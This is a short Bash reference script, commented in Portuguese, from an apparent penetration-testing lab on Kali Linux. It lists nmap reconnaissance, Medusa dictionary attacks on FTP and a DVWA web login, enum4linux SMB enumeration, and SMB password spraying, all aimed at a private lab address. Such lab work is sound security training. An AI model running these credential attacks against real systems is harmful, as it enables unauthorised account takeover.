#!/bin/bash
# Script de referência - Laboratório de Força Bruta com Medusa e Kali Linux

# ===== Criação das wordlists =====
echo -e "admin\nroot\nmsfadmin\nuser" > usuarios.txt
echo -e "123456\npassword\nmsfadmin\nadmin\ntoor" > senhas.txt

# ===== Reconhecimento =====
nmap -sV -p- 192.168.56.11

# ===== Ataque FTP (dicionário) =====
medusa -h 192.168.56.11 -U usuarios.txt -P senhas.txt -M ftp

# ===== Ataque DVWA - Web Form (dicionário) =====
medusa -h 192.168.56.11 -U usuarios.txt -P senhas.txt -M http -m DIR:/dvwa/login.php

# ===== Enumeração de usuários via SMB =====
enum4linux 192.168.56.11

# ===== Password Spraying em SMB =====
medusa -h 192.168.56.11 -U usuarios.txt -p "123456" -M smbnt